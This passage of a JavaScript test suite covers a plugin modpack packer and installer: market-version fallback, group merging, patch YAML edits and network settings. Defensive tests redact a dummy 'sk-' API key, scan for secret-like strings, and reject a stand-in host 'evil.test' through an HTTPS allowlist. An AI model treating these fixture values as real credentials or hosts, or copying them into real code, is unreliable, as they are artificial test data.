    options: { includePayload: true, includeConfig: false, includeLocalEdits: true, name: '本地改动包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const inspected = inspectPackBuffer(built.buffer, { config: baseConfig })
  assertEqual(inspected.manifest.plugins[0].localEdits, true, '这个包应当是「本地改动」模式')

  const home = tmpDir('overlay-home')
  const target = path.join(home, 'profiles', 'desktop')
  fs.mkdirSync(target, { recursive: true })
  fs.writeFileSync(path.join(target, 'package.json'), JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
  }, null, 2))
  fs.writeFileSync(path.join(target, 'cordis.patch.yml'), '[]\n')

  // 假管理器：像 pnpm 一样把「市场版」落进 node_modules，内容标记成 market
  const calls = []
  const run = await installPack({
    manifest: inspected.manifest,
    entries: inspected.entries,
    config: baseConfig,
    options: { force: true, applyConfig: false, keepLocal: false, enableBundles: false },
    context: {
      profileDir: target,
      installBundle: async (spec) => {
        calls.push(spec)
        const dir = path.join(target, 'node_modules', 'demo-plugin')
        fs.mkdirSync(dir, { recursive: true })
        fs.writeFileSync(path.join(dir, 'index.js'), '// market build\n')
        fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'demo-plugin', version: '9.9.9' }))
        return { changed: true, stage: 'install', application: 'applied', target: spec }
      },
      resolveMarket: async (plugin) => ({ spec: plugin.name + '@9.9.9', version: '9.9.9' }),
    },
  })
  assertEqual(run.ok, true, '安装应当成功：' + JSON.stringify(run.lines))
  assertEqual(calls[0], 'demo-plugin@9.9.9', '依赖应当是 名字@版本（市场识别成市场版），实际：' + calls[0])
  const installedFile = fs.readFileSync(path.join(target, 'node_modules', 'demo-plugin', 'index.js'), 'utf8')
  assert(!installedFile.includes('market build'), '包内的本地改动应当覆盖掉市场版的文件')
  assert(run.lines.some((line) => line.includes('本地改动覆盖上去')), '结果里要说清楚做过覆盖：' + JSON.stringify(run.lines.slice(-4)))
  const action = run.actions.find((a) => a.plugin === 'demo-plugin')
  assertEqual(action.source, 'market', '动作来源标成 market')
})

await testAsync('安装：市场版按 registry 装失败时，退回包里自带的那份并说明会显示成本地', async () => {
  const fx = await fixture()
  // 市场来源的完整包：载荷来自 registry（这里用假的 download 提供）
  const packed = await buildPack({
    selection: [{
      name: 'demo-plugin',
      source: 'npm',
      spec: '1.2.3',
      download: async () => ({
        pkg: { name: 'demo-plugin', version: '1.2.3', license: 'MIT', dsh: { client: { platform: 'web' } } },
        registry: 'https://registry.npmjs.org',
        tarball: '',
        integrity: '',
        entries: [
          { name: 'package.json', data: Buffer.from(JSON.stringify({ name: 'demo-plugin', version: '1.2.3', license: 'MIT' })) },
          { name: 'index.js', data: Buffer.from('export function apply() {}\n') },
        ],
      }),
    }],
    options: { name: '断网包', includePayload: true, includeConfig: false },
    context: packContext(baseConfig, fx.profileDir, fx.installed),
  })
  assertEqual(packed.manifest.plugins[0].source, 'npm', '这份来自市场')
  const inspected = inspectPackBuffer(packed.buffer, { config: baseConfig, force: true })
  const targetHome = tmpDir('market-registry-down')
  const targetProfile = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(targetProfile, { recursive: true })
  fs.writeFileSync(path.join(targetProfile, 'package.json'), JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
  }, null, 2))
  fs.writeFileSync(path.join(targetProfile, 'cordis.patch.yml'), '[]\n')
  const specs = []
  const run = await installPack({
    manifest: inspected.manifest,
    entries: inspected.entries,
    config: baseConfig,
    options: { applyConfig: false, keepLocal: false, enableBundles: false, deferExisting: false, force: true },
    context: {
      profileDir: targetProfile,
      runCli: async (_profile, args) => {
        const spec = args[args.length - 1]
        specs.push(spec)
        return { code: spec.startsWith('file:') ? 0 : 1, output: spec }
      },
    },
  })
  assertEqual(specs[0], 'demo-plugin@1.2.3', '先按清单里的版本号装市场版，实际：' + specs[0])
  assert(String(specs[1] || '').startsWith('file:'), '失败后要退回包内副本，实际：' + specs[1])
  assert(run.lines.some((line) => line.includes('改用包内自带的那份重试')), '要说明回退原因：' + JSON.stringify(run.lines))
  assert(run.lines.some((line) => line.includes('显示成本地安装')), '要提醒市场会显示成本地：' + JSON.stringify(run.lines))
})

await testAsync('安装：市场来源的包不必再问 registry，也不会退回包内 file: 副本', async () => {
  // 以前这里会先问一次 registry（msgs 之外还要一次网络）；离线或 registry 抖动时拿不到，
  // 就退回包内副本，profile 里写成 file:，插件市场便把它显示成「本地安装」。
  const targetHome = tmpDir('market-identity')
  const targetProfile = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(targetProfile, { recursive: true })
  fs.writeFileSync(path.join(targetProfile, 'package.json'), JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
  }, null, 2))
  fs.writeFileSync(path.join(targetProfile, 'cordis.patch.yml'), '[]\n')
  const manifest = normalizeManifest({
    schema: 1,
    kind: 'dsh-modpack',
    format: 'full',
    createdAt: new Date().toISOString(),
    name: '市场身份包',
    plugins: [{ name: 'demo-plugin', version: '2.3.4', source: 'npm', dirName: 'demo-plugin' }],
  })
  const calls = []
  const run = await installPack({
    manifest,
    entries: [],
    config: baseConfig,
    options: { applyConfig: false, keepLocal: false, enableBundles: false, deferExisting: false },
    context: {
      profileDir: targetProfile,
      // registry 完全不可用：一次网络都不该发
      resolveMarket: async () => { throw new Error('不该被调用：清单里已经有版本号') },
      installBundle: async (spec) => {
        calls.push(spec)
        return { changed: true, stage: 'install', application: 'applied', target: spec }
      },
    },
  })
  assertEqual(calls[0], 'demo-plugin@2.3.4', '应当直接用清单里的版本号按市场安装，实际：' + calls[0])
  assert(run.actions.every((a) => a.action !== 'install' || a.ok), '不该失败：' + JSON.stringify(run.actions))
  assert(!run.lines.some((line) => line.includes('显示成本地安装')), '按市场装成时不该出现「本地」告警')
})

await testAsync('安装：按组打包的插件装到有插件市场的机器上会并进同名分组', async () => {
  const targetHome = tmpDir('group-merge')
  const targetProfile = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(targetProfile, { recursive: true })
  fs.writeFileSync(path.join(targetProfile, 'package.json'), JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
  }, null, 2))
  fs.writeFileSync(path.join(targetProfile, 'cordis.patch.yml'), '[]\n')
  // 目标机器已经装了插件市场，并且自己有一组别人的分组
  const marketDir = path.join(targetProfile, '.dsh-market')
  fs.mkdirSync(marketDir, { recursive: true })
  const stateFile = path.join(marketDir, 'state.json')
  fs.writeFileSync(stateFile, JSON.stringify({
    version: 3,
    groups: { bili: ['keep-me'], work: ['other-plugin'] },
    groupOrder: ['bili', 'work'],
    disabled: ['keep-me'],
  }, null, 2))

  const manifest = normalizeManifest({
    schema: 1,
    kind: 'dsh-modpack',
    format: 'full',
    createdAt: new Date().toISOString(),
    name: '分组包',
    plugins: [
      { name: 'demo-plugin', version: '2.3.4', source: 'npm', dirName: 'demo-plugin', group: 'bili' },
      { name: 'solo-plugin', version: '1.0.0', source: 'npm', dirName: 'solo-plugin' },
    ],
  })
  const run = await installPack({
    manifest,
    entries: [],
    config: baseConfig,
    options: { applyConfig: false, keepLocal: false, enableBundles: false, deferExisting: false },
    context: {
      profileDir: targetProfile,
      installBundle: async (spec) => ({ changed: true, stage: 'install', application: 'applied', target: spec }),
    },
  })
  assert(run.ok, '应当装成功：' + JSON.stringify(run.actions))
  const state = JSON.parse(fs.readFileSync(stateFile, 'utf8'))
  assertEqual(state.groups.bili.join(','), 'keep-me,demo-plugin', '同名分组应当合并成员，实际：' + JSON.stringify(state.groups))
  assertEqual(state.groups.work.join(','), 'other-plugin', '别的分组不能被动')
  assertEqual(state.groupOrder.join(','), 'bili,work', '分组顺序保持，新组才追加')
  assertEqual(state.disabled.join(','), 'keep-me', '停用名单要原样保留')
  assertEqual(state.version, 3, '状态文件里其它键要原样保留')
  assert(!state.groups.bili.includes('solo-plugin'), '没归组的不该被塞进分组')
  assert(run.lines.some((line) => line.includes('并入插件市场')), '结果里要说明分组已并入')
  assert(run.actions.some((a) => a.action === 'group' && a.ok), '应当有一条分组动作')
})

await testAsync('安装：目标 profile 没装插件市场时不写分组，但要说明', async () => {
  const targetHome = tmpDir('group-no-market')
  const targetProfile = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(targetProfile, { recursive: true })
  fs.writeFileSync(path.join(targetProfile, 'package.json'), JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
  }, null, 2))
  fs.writeFileSync(path.join(targetProfile, 'cordis.patch.yml'), '[]\n')
  const manifest = normalizeManifest({
    schema: 1,
    kind: 'dsh-modpack',
    format: 'full',
    createdAt: new Date().toISOString(),
    name: '无市场分组包',
    plugins: [{ name: 'demo-plugin', version: '2.3.4', source: 'npm', dirName: 'demo-plugin', group: 'bili' }],
  })
  const run = await installPack({
    manifest,
    entries: [],
    config: baseConfig,
    options: { applyConfig: false, keepLocal: false, enableBundles: false, deferExisting: false },
    context: {
      profileDir: targetProfile,
      installBundle: async (spec) => ({ changed: true, stage: 'install', application: 'applied', target: spec }),
    },
  })
  assert(!fs.existsSync(path.join(targetProfile, '.dsh-market')), '没装市场就不该凭空建市场目录')
  assert(run.lines.some((line) => line.includes('没装插件市场')), '要说明为什么没写分组：' + JSON.stringify(run.lines))
})

await testAsync('安装：市场来源退回包内副本时会明确提示「市场会显示成本地」', async () => {
  const targetHome = tmpDir('market-fallback')
  const targetProfile = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(targetProfile, { recursive: true })
  fs.writeFileSync(path.join(targetProfile, 'package.json'), JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
  }, null, 2))
  fs.writeFileSync(path.join(targetProfile, 'cordis.patch.yml'), '[]\n')
  const manifest = normalizeManifest({
    schema: 1,
    kind: 'dsh-modpack',
    format: 'lite',
    createdAt: new Date().toISOString(),
    name: '回退包',
    plugins: [{ name: 'demo-plugin', version: '', source: 'npm' }],
  })
  const run = await installPack({
    manifest,
    entries: [],
    config: baseConfig,
    options: { applyConfig: false, keepLocal: false, enableBundles: false, deferExisting: false },
    context: {
      profileDir: targetProfile,
      resolveMarket: async () => null,
      resolveSource: async () => {
        const dir = path.join(targetHome, 'resolved', 'demo-plugin')
        fs.mkdirSync(dir, { recursive: true })
        fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'demo-plugin', version: '0.0.1' }))
        return dir
      },
      runCli: async () => ({ code: 0, output: 'fake' }),
    },
  })
  assertEqual(run.ok, true, '装包内副本本身应当成功')
  assert(run.lines.some((line) => line.includes('显示成本地安装')), '回退到包内副本时要说明市场会显示成本地：' + JSON.stringify(run.lines))
})

await testAsync('安装：包里取自市场时，关掉「优先市场」也仍按市场版本装', async () => {
  const targetHome = tmpDir('market-source')
  const targetProfile = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(targetProfile, { recursive: true })
  fs.writeFileSync(path.join(targetProfile, 'package.json'), JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
  }, null, 2))
  fs.writeFileSync(path.join(targetProfile, 'cordis.patch.yml'), '[]\n')
  const manifest = normalizeManifest({
    schema: 1,
    kind: 'dsh-modpack',
    format: 'lite',
    createdAt: new Date().toISOString(),
    name: '市场来源包',
    plugins: [{ name: 'demo-plugin', version: '1.2.3', source: 'npm' }],
  })
  const calls = []
  const run = await installPack({
    manifest,
    entries: [],
    config: baseConfig,
    options: { preferMarket: false, applyConfig: false, keepLocal: false, enableBundles: false, deferExisting: false },
    context: {
      profileDir: targetProfile,
      resolveMarket: async (plugin) => ({ spec: plugin.name + '@' + plugin.version, version: plugin.version }),
      runCli: async (profile, args) => { calls.push(args[args.length - 1]); return { code: 0, output: 'fake' } },
    },
  })
  assertEqual(run.ok, true, '安装应成功')
  assertEqual(calls[calls.length - 1], 'demo-plugin@1.2.3', '市场来源的包关了开关也走市场版本，实际：' + calls[calls.length - 1])
  const action = run.actions.find((a) => a.plugin === 'demo-plugin')
  assertEqual(action.source, 'market', '动作里要标成市场来源')
})

await testAsync('独立安装器：市场来源的插件先按市场版本装，失败才退回包内那份', async () => {
  const source = fs.readFileSync(new URL('../assets/install-stub.mjs', import.meta.url), 'utf8')
  assert(source.includes("plugin.source === 'npm' || plugin.source === 'market'"), '安装器要识别市场来源')
  assert(
    source.indexOf("from: 'market'") < source.indexOf("from: 'pack'"),
    '市场那次尝试要排在包内副本之前',
  )
  assert(source.includes('市场版本没装上，改用包内自带的那份再试一次'), '失败要提示退回包内副本')
})

// —— 优化项：配置擦除、扫描去重、管理器安装 ——
test('配置快照：疑似凭据在打包前就被擦掉', () => {
  const patch = [
    '- id: demo-plugin',
    '  name: demo-plugin',
    '  config:',
    '    apiKey: sk-abcdefghijklmnopqrstuvwxyz',
    '    endpoint: https://example.com/v1',
    '    apiKeyEnv: DEMO_KEY',
    '',
  ].join('\n')
  const { captured, notes } = captureConfigs(patch, [{ name: 'demo-plugin' }], (text) => parseYaml(text))
  const snap = captured.get('demo-plugin')
  assert(snap, '应抓到这份配置')
  assertEqual(snap.config.apiKey, '${REDACTED}')
  assertEqual(snap.config.endpoint, 'https://example.com/v1')
  assertEqual(snap.config.apiKeyEnv, 'DEMO_KEY', '写环境变量名的字段不该被误伤')
  assertEqual(snap.configRedacted, ['apiKey'])
  assert(notes.some((note) => note.includes('REDACTED')), '应说明擦了哪里')
})

test('扫描：同内容的多份文件各自报一次，不重复扫', () => {
  const body = Buffer.from('const key = "sk-abcdefghijklmnopqrstuvwxyz"\n')
  const scan = scanEntries([
    { name: 'a/lib/x.js', data: body },
    { name: 'b/lib/x.js', data: body },
  ])
  const a = scan.findings.filter((f) => f.file === 'a/lib/x.js')
  const b = scan.findings.filter((f) => f.file === 'b/lib/x.js')
  assert(a.length > 0, '第一份要报')
  assertEqual(b.map((f) => f.rule), a.map((f) => f.rule), '第二份应复用同一批规则命中')
})

await testAsync('安装：宿主有插件管理器时走服务，不再调命令行', async () => {
  const targetHome = tmpDir('manager-home')
  const target = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(target, { recursive: true })
  fs.writeFileSync(path.join(target, 'package.json'), JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
  }, null, 2))
  fs.writeFileSync(path.join(target, 'cordis.patch.yml'), '[]\n')
  const { profileDir, installed } = await fixture()
  const built = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile', mode: 'local' }],
    options: { includePayload: true, includeConfig: false, name: '管理器安装' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const inspected = inspectPackBuffer(built.buffer, { config: baseConfig })
  const managerCalls = []
  let cliCalls = 0
  const run = await installPack({
    manifest: inspected.manifest,
    entries: inspected.entries,
    config: baseConfig,
    options: { force: true, applyConfig: false, keepLocal: false, enableBundles: true },
    context: {
      profileDir: target,
      installBundle: async (spec, opts) => {
        managerCalls.push({ spec, opts })
        return { changed: true, stage: 'install', target: spec, application: 'restart-required' }
      },
      runCli: async () => { cliCalls += 1; return { code: 0, output: 'cli' } },
      resolveMarket: async () => null,
    },
  })
  assertEqual(run.ok, true)
  assertEqual(managerCalls.length, 1, '应该只调用一次插件管理器')
  assert(managerCalls[0].spec === 'demo-plugin@1.2.3', '完整包应先按市场版本交给管理器（依赖写成 ^版本，市场才认市场版），实际：' + managerCalls[0].spec)
  assertEqual(cliCalls, 0, '走管理器时不该再调命令行')
  assertEqual(run.needsRestart, true, '管理器说要重启，结果也要说要重启')
})

await testAsync('打包策略：完整包带本体，轻量包只记版本，混合包只把需要的插件打成完整', async () => {
  const { profileDir, installed } = await fixture()
  const base = { selection: [{ name: 'demo-plugin', source: 'profile', mode: 'local' }], config: { ...DEFAULT_CONFIG }, context: { profileDir, installed, dshVersion: '1.0.0', parsePatch: (t) => parseYaml(t), patchText: '[]\n' } }
  const full = await buildPack({ ...base, options: { confirmLicense: true, strategy: 'full' } })
  const lite = await buildPack({ ...base, options: { confirmLicense: true, strategy: 'lite' } })
  const hybrid = await buildPack({ ...base, options: { confirmLicense: true, strategy: 'hybrid' } })
  const hybridBase = await buildPack({ ...base, selection: [{ name: 'demo-plugin', source: 'profile', mode: 'base' }], options: { confirmLicense: true, strategy: 'hybrid' } })
  assertEqual(full.manifest.format, 'full')
  assertEqual(lite.manifest.format, 'lite')
  assertEqual(hybrid.manifest.format, 'hybrid')
  const fullNames = readZip(full.buffer).map((e) => e.name)
  const liteNames = readZip(lite.buffer).map((e) => e.name)
  const hybridNames = readZip(hybrid.buffer).map((e) => e.name)
  const hybridBaseNames = readZip(hybridBase.buffer).map((e) => e.name)
  assert(fullNames.some((n) => n.startsWith('plugins/')), '完整包应带插件本体')
  assert(!liteNames.some((n) => n.startsWith('plugins/')), '轻量包不该带插件本体')
  // 混合包按插件分档：要带走本机改动的（mode: local）连本体一起打，按原版装的（mode: base）只记版本
  assert(hybridNames.some((n) => n.startsWith('plugins/')), '混合包：要带走本机改动的插件应连本体一起打')
  assertEqual(hybrid.manifest.plugins[0].embedded, true, '这个插件在混合包里应标 embedded')
  assert(!hybridBaseNames.some((n) => n.startsWith('plugins/')), '混合包：按原版装的插件只记版本')
  assertEqual(hybridBase.manifest.plugins[0].embedded, false, '按原版装的插件不该 embedded')
  assert(hybrid.size > lite.size, '混合包比轻量包大一点（带上了需要完整打包的那部分）')
  assert(hybrid.size < full.size, '混合包应比完整包小（不是所有插件都带本体）')
})

test('混合包：安装侧按「包里有没有这个插件的目录」决定连不联网', () => {
  const installSrc = fs.readFileSync(new URL('../lib/install.mjs', import.meta.url), 'utf8')
  const stubSrc = fs.readFileSync(new URL('../assets/install-stub.mjs', import.meta.url), 'utf8')
  assert(installSrc.includes('let embedded = false'), '安装逻辑应记下这个插件是不是随包带来')
  assert(installSrc.includes('if (pluginPayload(entries, plugin.dirName || plugin.name).length > 0)'), '包里带代码就直接用包内副本')
  assert(installSrc.includes('if (!embedded) {'), '只有没带代码的插件才需要联网取包')
  assert(stubSrc.includes('const hasCode = fs.existsSync(packedDir)'), '独立安装器也按插件判断，而不是看整包 format')
})


test('策略可用性：没有确定版本号又不能自带代码的插件，连混合包也选不了', () => {
  const src = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(src.includes("id: 'lite'"), '应有轻量包策略描述')
  assert(src.includes("id: 'hybrid'"), '应有混合包策略描述')
  assert(src.includes('这些插件没有确定的版本号'), '不可选时要给出原因')
  // 判定逻辑集中在一个地方算：路由与打包校验共用，避免两边不一致
  assert(src.includes('const computePlan = (selection) =>'), '策略判定应抽成 computePlan')
  assert(src.includes('const versionOf = (item, entry) =>'), '版本号要能从 spec（名字@版本）里抠出来')
  assert(src.includes('const liteBlockers = []'), '轻量包的可选性要有单独判定')
  assert(src.includes('带不走配置与数据'), '给某插件选了自定义配置时，轻量包要说明带不走')
  // 混合包：本机有代码的插件（没有确定版本也可以连本体打进来），只有「没版本又没代码」才拦
  assert(src.includes('const noCodeNoVersion = noVersion.filter((r) => !r.local)'), '混合包应只拦「没版本也没代码」的插件')
  assert(src.includes('本机又没装、取不到代码'), '混合包被拦时要说明原因')
  assert(src.includes("/dsh-modpack-kit/api/pack/plan"), '应有策略可用性路由')
  assert(src.includes('return json(res, 200, { ok: true, ...computePlan(selection) })'), '路由应复用 computePlan')
  assert(src.includes('这个打包策略现在不适用：'), '打包时要再校验一次策略，不能只靠界面')
  assert(src.includes('strategy: (() => {'), '打包时应透传 strategy')
})

test('打包界面：策略三选一、安全检查勾选已隐藏、版本号只读', () => {
  const src = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(src.includes('STRATEGY_INFO'), '应有三策略卡片说明')
  assert(src.includes('/pack/plan'), '界面应向服务端问策略可用性')
  assert(src.includes('打包策略（必选）'), '标题应是「打包策略（必选）」')
  assert(!src.includes('"包选项"'), '旧的「包选项」标题应已换掉')
  assert(src.includes('const planEntries = Array.isArray(plan) ? plan : []'), '应把判定结果整理成 planEntries')
  assert(src.includes('const currentBlocked = (() => {'), '当前策略不适用时要能看出来')
  assert(src.includes('"不可选"'), '不可选的卡片要有「不可选」标记')
  assert(src.includes('cursor: disabled ? "not-allowed" : "pointer"'), '不可选的卡片鼠标应是禁止符号')
  assert(src.includes('firePackNag(item.reason || "这个策略现在不能选")'), '点不可选的卡片要弹出原因')
  assert(src.includes('strategyNotice'), '当前策略不适用时要给提示并可一键换')
  assert(!src.includes('包含插件本体（关=轻量版）'), '懒人/轻量勾选应已删除')
  assert(!src.includes('打包前安全检测（强制）'), '安全检查勾选应隐藏')
  assert(!src.includes('onChange: (e) => setSpec(entry.name, e.target.value)'), '版本号不该能手改')
})

test('安装预览：逐插件勾选、问题优先、分组同步与整体启用选项都在', () => {
  const src = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(src.includes('const previewRows ='), '应算出按问题排序的预览行')
  assert(src.includes('.sort((a, b) => (b.problems.length > 0 ? 1 : 0) - (a.problems.length > 0 ? 1 : 0))'), '有问题的插件应排前面')
  assert(src.includes('安装后整体启用'), '应有整体启用开关')
  assert(src.includes('安装后同步插件市场分组'), '应有分组同步开关')
  assert(src.includes('包内配置'), '每个插件可选包内配置')
  assert(src.includes('保持本机'), '每个插件可选保持本机配置')
})

await testAsync('安装：插件管理器报错时自动退回命令行', async () => {
  const targetHome = tmpDir('manager-fallback')
  const target = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(target, { recursive: true })
  fs.writeFileSync(path.join(target, 'package.json'), JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
  }, null, 2))
  fs.writeFileSync(path.join(target, 'cordis.patch.yml'), '[]\n')
  const { profileDir, installed } = await fixture()
  const built = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile', mode: 'local' }],
    options: { includePayload: true, includeConfig: false, name: '管理器退回' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const inspected = inspectPackBuffer(built.buffer, { config: baseConfig })
  let cliCalls = 0
  const run = await installPack({
    manifest: inspected.manifest,
    entries: inspected.entries,
    config: baseConfig,
    options: { force: true, applyConfig: false, keepLocal: false, enableBundles: false },
    context: {
      profileDir: target,
      installBundle: async () => { throw new Error('pnpm 起不来') },
      runCli: async () => { cliCalls += 1; return { code: 0, output: 'cli ok' } },
      resolveMarket: async () => null,
    },
  })
  assertEqual(run.ok, true)
  assertEqual(cliCalls, 1, '管理器失败后应该用命令行补一次')
  assert(run.lines.some((line) => line.includes('改用命令行重试')), '应留下退回说明')
})

await testAsync('patch yml：只有注释和 [] 的空文档也能安全追加（新 profile 的默认写法）', async () => {
  const { upsertPatchItem, parseYaml } = await import('../lib/yamlish.mjs')
  const before = '# Your patch layer for this dsh profile, applied after every bundle layer:\n[]\n'
  const { text: after, action } = upsertPatchItem(before, { id: 'demo', name: 'demo-plugin', config: { a: 1 } })
  assertEqual(action, 'inserted')
  const parsed = parseYaml(after)
  assertEqual(parsed.length, 1, '追加后应当只有一个条目，实际解析：' + JSON.stringify(parsed))
  assertEqual(parsed[0].id, 'demo')
})

await testAsync('patch yml：同一个 id 有多条时改最后那条，并清掉前面的重复', async () => {
  const { upsertPatchItem, parseYaml } = await import('../lib/yamlish.mjs')
  const before = [
    '- id: demo',
    '  name: demo-plugin',
    '  config:',
    '    enabled: true',
    '- id: demo',
    '  name: demo-plugin',
    '  disabled: true',
    '',
  ].join('\n')
  const { text: after, action } = upsertPatchItem(before, { id: 'demo', name: 'demo-plugin', config: { enabled: false } })
  assertEqual(action, 'replaced')
  const parsed = parseYaml(after)
  assertEqual(parsed.length, 1, '重复条目应当合并成一条，实际：' + JSON.stringify(parsed))
  assertEqual(parsed[0].config.enabled, false, '应当改到生效的那条（最后一条）上')
  assert(!parsed[0].disabled, "被合并掉的那条 disabled 不该复活")
})

await testAsync('打包页草稿：勾选与选项留在内存里，切页签不丢；不落 localStorage', async () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(source.includes('const packDraft = { value: { selected: null, options: null }'), '要有模块级草稿容器')
  assert(source.includes('const [selected, setSelected] = useState(() =>'), '勾选状态要从草稿恢复')
  assert(source.includes('setPackDraft({ selected })'), '勾选变化要写回草稿')
  assert(source.includes('setPackDraft({ options })'), '打包选项变化也要写回草稿')
  assert(!source.includes('localStorage.setItem("dsh-modpack-kit:draft'), '草稿不能落盘：重启 DSH 就该重置')
})

test('网络层：只放 https，而且主机要在允许列表里', () => {
  const config = { allowHosts: ['registry.npmjs.org', 'example.com'] }
  assertAllowedUrl('https://registry.npmjs.org/dsh-modpack-kit', config)
  assertAllowedUrl('https://cdn.registry.npmjs.org:443/x', config)
  assertAllowedUrl('https://www.example.com/a', config)
  let error = null
  try { assertAllowedUrl('http://registry.npmjs.org/x', config) } catch (e) { error = e }
  assert(error && /只允许 https/u.test(error.message), 'http 应被拒')
  error = null
  try { assertAllowedUrl('https://evil.test/x', config) } catch (e) { error = e }
  assert(error && /不在允许列表/u.test(error.message), '白名单外主机应被拒')
})

test('网络层：curl 输出能拆出状态码、头与体', () => {
  const parsed = parseCurlResponse(Buffer.from('HTTP/1.1 302 Found\r\nlocation: https://registry.npmjs.org/x\r\nset-cookie: a=1\r\n\r\nhello', 'latin1'))
  assertEqual(parsed.status, 302)
  assertEqual(parsed.headers.get('location'), 'https://registry.npmjs.org/x')
  assertEqual(parsed.body.toString('utf8'), 'hello')
})

test('网络层：超时与重试有默认值，且被夹在合理范围', () => {
  assertEqual(DEFAULT_CONFIG.netTimeoutSeconds, NET_DEFAULTS.timeoutMs / 1000)
  assertEqual(DEFAULT_CONFIG.netRetries, NET_DEFAULTS.retries)
  assertEqual(DEFAULT_CONFIG.curlFallback, true)
  assertEqual(clampConfig({ ...DEFAULT_CONFIG, netTimeoutSeconds: 9999 }).netTimeoutSeconds, 120)
  assertEqual(clampConfig({ ...DEFAULT_CONFIG, netTimeoutSeconds: 1 }).netTimeoutSeconds, 5)
  assertEqual(clampConfig({ ...DEFAULT_CONFIG, netRetries: 99 }).netRetries, 5)
})

test('市场分组：读人家的 state.json，缺失就当作没有分组', () => {
  const home = tmpDir('groups-home')
  const profile = path.join(home, 'profiles', 'desktop')
  fs.mkdirSync(path.join(profile, '.dsh-market'), { recursive: true })
  fs.writeFileSync(path.join(profile, '.dsh-market', 'state.json'), JSON.stringify({
    groups: { bili: ['a', 'b', 'ghost', 'a'], other: [] },
    groupOrder: ['bili', 'missing', 'other'],
    disabled: ['a', 'a'],
  }))
  const market = readMarketGroups(profile)
  assertEqual(market.present, true)
  assertEqual(market.order.join(','), 'bili,other')
  assertEqual(market.groups.bili.join(','), 'a,b,ghost')
  assertEqual(market.disabled.join(','), 'a')
  assertEqual(readMarketGroups(path.join(home, 'nope')).present, false)
  fs.writeFileSync(path.join(profile, '.dsh-market', 'state.json'), 'not json')
  assertEqual(readMarketGroups(profile).present, false)
})

test('市场分组：成员分成本机有与没有的，其余进未分组', () => {
  const market = { present: true, order: ['bili'], groups: { bili: ['a', 'ghost'] }, disabled: [] }
  const view = groupViews([{ name: 'a' }, { name: 'c' }], market)
  assertEqual(view.groups.length, 1)
  assertEqual(view.groups[0].members.join(','), 'a')
  assertEqual(view.groups[0].missing.join(','), 'ghost')
  assertEqual(view.ungrouped.join(','), 'c')
  assertEqual(groupViews([{ name: 'a' }], { present: false, order: [], groups: {}, disabled: [] }).ungrouped.join(','), 'a')
})

test('分组管理：与插件市场同一套规则，保留其它状态字段', () => {
  assert(isValidGroupName('我的 分组-A_1'), '中英文数字空格下划线连字符可用')
  assert(!isValidGroupName(''), '空名拒绝')
  assert(!isValidGroupName('a/b'), '路径分隔符拒绝')
  assert(!isValidGroupName('x'.repeat(41)), '超过 40 字拒绝')
  const home = tmpDir('groups-mutate')
  const profile = path.join(home, 'profiles', 'desktop')
  fs.mkdirSync(path.join(profile, '.dsh-market'), { recursive: true })
  const stateFile = path.join(profile, '.dsh-market', 'state.json')
  fs.writeFileSync(stateFile, JSON.stringify({
    disabled: ['keep-disabled'],
    installTimes: { foo: 123 },
    groups: { old: ['a', 'ghost'] },
    groupOrder: ['old'],
    groupOrigins: { old: { source: 'user' } },
    extra: 'keep',
  }, null, 2))
  const options = { installed: new Set(['a', 'b', 'theme1', 'theme2']), themes: new Set(['theme1', 'theme2']) }
  const created = mutateMarketGroups(profile, { action: 'create', name: '新组' }, options)
  assert(created.ok, '新建分组成功')
  assertEqual(created.groupOrder.join(','), 'old,新组')
  assert(!mutateMarketGroups(profile, { action: 'create', name: '新组' }, options).ok, '重名拒绝')
  assert(!mutateMarketGroups(profile, { action: 'create', name: '' }, options).ok, '非法名拒绝')
  const renamed = mutateMarketGroups(profile, { action: 'rename', name: 'old', newName: '分组二' }, options)
  assert(renamed.ok, '重命名成功')
  assertEqual(renamed.groupOrder.join(','), '分组二,新组')
  const members = mutateMarketGroups(profile, { action: 'set-members', name: '分组二', members: ['b', 'dshmarket', 'ghost', 'b'] }, options)
  assert(members.ok, '设置成员成功')
  assertEqual(members.groups['分组二'].join(','), 'b', '只留已安装成员并排除市场自己、去重')
  assert(!mutateMarketGroups(profile, { action: 'set-members', name: '分组二', members: ['theme1', 'theme2'] }, options).ok, '每组最多一个主题')
  assert(!mutateMarketGroups(profile, { action: 'set-members', name: '缺', members: [] }, options).ok, '不存在的组拒绝')
  const raw = JSON.parse(fs.readFileSync(stateFile, 'utf8'))
  assertEqual(raw.disabled.join(','), 'keep-disabled', '保留停用名单')
  assertEqual(raw.installTimes.foo, 123, '保留安装时间')
  assertEqual(raw.extra, 'keep', '保留未知字段')
